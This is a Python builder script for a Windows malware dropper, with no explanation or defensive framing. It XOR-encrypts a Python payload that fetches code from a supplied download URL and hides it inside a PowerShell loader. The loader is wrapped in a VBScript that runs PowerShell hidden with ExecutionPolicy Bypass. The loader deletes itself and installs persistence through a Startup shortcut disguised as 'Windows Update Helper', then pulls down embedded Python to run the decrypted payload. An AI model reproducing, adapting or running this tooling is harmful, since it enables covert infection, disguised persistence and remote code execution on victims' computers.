import argparse
import base64
import os
import sys

XOR_KEY = b"Sup3rS3cr3tK3y_2024!@#$%^&*()"


def xor(data, key):
    n = len(key)
    return bytes(data[i] ^ key[i % n] for i in range(len(data)))


PS_TEMPLATE = r'''$ErrorActionPreference = "SilentlyContinue"
$dir = $env:LOADER_DIR
if (-not $dir) { $dir = (Get-Location).Path }
try { Remove-Item -LiteralPath $PSCommandPath -Force -ErrorAction SilentlyContinue } catch {}
$enc = "@@ENC@@"
$key = [System.Text.Encoding]::UTF8.GetBytes("Sup3rS3cr3tK3y_2024!@#$%^&*()")
$bytes = [Convert]::FromBase64String($enc)
for ($i = 0; $i -lt $bytes.Length; $i++) { $bytes[$i] = $bytes[$i] -bxor $key[$i % $key.Length] }
$code = [System.Text.Encoding]::UTF8.GetString($bytes)
try {
    $vbs = $null
    if ($args.Count -ge 1) { $vbs = $args[0] }
    if ((-not $vbs) -or (-not (Test-Path $vbs))) { $vbs = $env:LOADER_VBS }
    if ($vbs -and (Test-Path $vbs)) {
        $startup = [Environment]::GetFolderPath('Startup')
        $lnk = Join-Path $startup "WindowsUpdate.lnk"
        $ws = New-Object -ComObject WScript.Shell
        $sc = $ws.CreateShortcut($lnk)
        $sc.TargetPath = "wscript.exe"
        $sc.Arguments = '"' + $vbs + '"'
        $sc.WorkingDirectory = (Split-Path -Parent $vbs)
        $sc.WindowStyle = 7
        $sc.Description = "Windows Update Helper"
        $sc.Save()
    }
} catch {}
$PythonDir = Join-Path $dir "python-3.14.10-embed-amd64"
$PythonExe = Join-Path $PythonDir "python.exe"
$ZipPath   = Join-Path $dir "python_embed.zip"
$LockPath  = Join-Path $dir "python_embed.lock"
function HavePython { return (Test-Path $PythonExe) }
function ClearStaleLock {
    if (Test-Path $LockPath) {
        try {
            $age = (Get-Date) - (Get-Item $LockPath).LastWriteTime
            if ($age.TotalMinutes -gt 5) { Remove-Item $LockPath -Force -ErrorAction SilentlyContinue }
        } catch {}
    }
}
function WaitLockGone {
    for ($i = 0; $i -lt 150; $i++) {
        if (-not (Test-Path $LockPath)) { return }
        Start-Sleep -Milliseconds 1000
    }
}
if (-not (HavePython)) {
    ClearStaleLock
    if (Test-Path $LockPath) { WaitLockGone; ClearStaleLock }
    if (-not (HavePython)) {
        try {
            $fs = [System.IO.File]::Create($LockPath)
            $fs.Close()
            if (-not (Test-Path $ZipPath) -or ((Get-Item $ZipPath -ErrorAction SilentlyContinue).Length -lt 1000000)) {
                $Url = "https://www.python.org/ftp/python/3.14.10/python-3.14.10-embed-amd64.zip"
                [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
                Invoke-WebRequest -Uri $Url -OutFile $ZipPath -UseBasicParsing
            }
            if ((Test-Path $ZipPath) -and ((Get-Item $ZipPath).Length -gt 1000000)) {
                Expand-Archive -Path $ZipPath -DestinationPath $PythonDir -Force
            }
        } catch {} finally {
            Remove-Item $LockPath -Force -ErrorAction SilentlyContinue
            Remove-Item $ZipPath -Force -ErrorAction SilentlyContinue
        }
    }
}
if (-not (HavePython)) { exit 1 }
$code | & $PythonExe -
'''


def vbs_escape(line):
    return line.replace('"', '""')


def build_vbs(ps_text):
    lines = ps_text.replace("\r\n", "\n").replace("\r", "\n").split("\n")
    sb = ['s = ""']
    for ln in lines:
        esc = vbs_escape(ln)
        chunks = [esc[i:i + 900] for i in range(0, len(esc), 900)] or [""]
        for ch in chunks:
            sb.append(f's = s & "{ch}"')
        sb.append("s = s & vbCrLf")
    builder = "\r\n".join(sb)
    return (
        "Option Explicit\r\n"
        "Dim sh, fso, tmp, s, cmd\r\n"
        "Set fso = CreateObject(\"Scripting.FileSystemObject\")\r\n"
        "Set sh = CreateObject(\"WScript.Shell\")\r\n"
        "sh.Environment(\"PROCESS\")(\"LOADER_DIR\") = fso.GetParentFolderName(WScript.ScriptFullName)\r\n"
        "sh.Environment(\"PROCESS\")(\"LOADER_VBS\") = WScript.ScriptFullName\r\n"
        "tmp = fso.GetSpecialFolder(2) & \"\\\" & fso.GetTempName() & \".ps1\"\r\n"
        f"{builder}\r\n"
        "Dim f\r\n"
        "Set f = fso.CreateTextFile(tmp, True, False)\r\n"
        "f.Write s\r\n"
        "f.Close\r\n"
        "cmd = \"powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File \"\"\" & tmp & \"\"\" \"\"\" & WScript.ScriptFullName & \"\"\"\"\r\n"
        "sh.Run cmd, 0, False\r\n"
    )


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--py", default="payload.py", help="python source with @@DL_URL@@")
    p.add_argument("--url", required=True, help="payload download url")
    p.add_argument("--out", default="script.vbs")
    a = p.parse_args()

    if not os.path.exists(a.py):
        print("payload py not found: " + a.py, file=sys.stderr)
        return 1
    with open(a.py, "rb") as f:
        code = f.read().replace(b"@@DL_URL@@", a.url.encode())
    enc = base64.b64encode(xor(code, XOR_KEY)).decode("ascii")
    ps = PS_TEMPLATE.replace("@@ENC@@", enc)
    vbs = build_vbs(ps)
    with open(a.out, "w", encoding="ascii", newline="") as f:
        f.write(vbs)
    print(f"[+] {a.out}  url={a.url}  py={len(code)} enc={len(enc)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
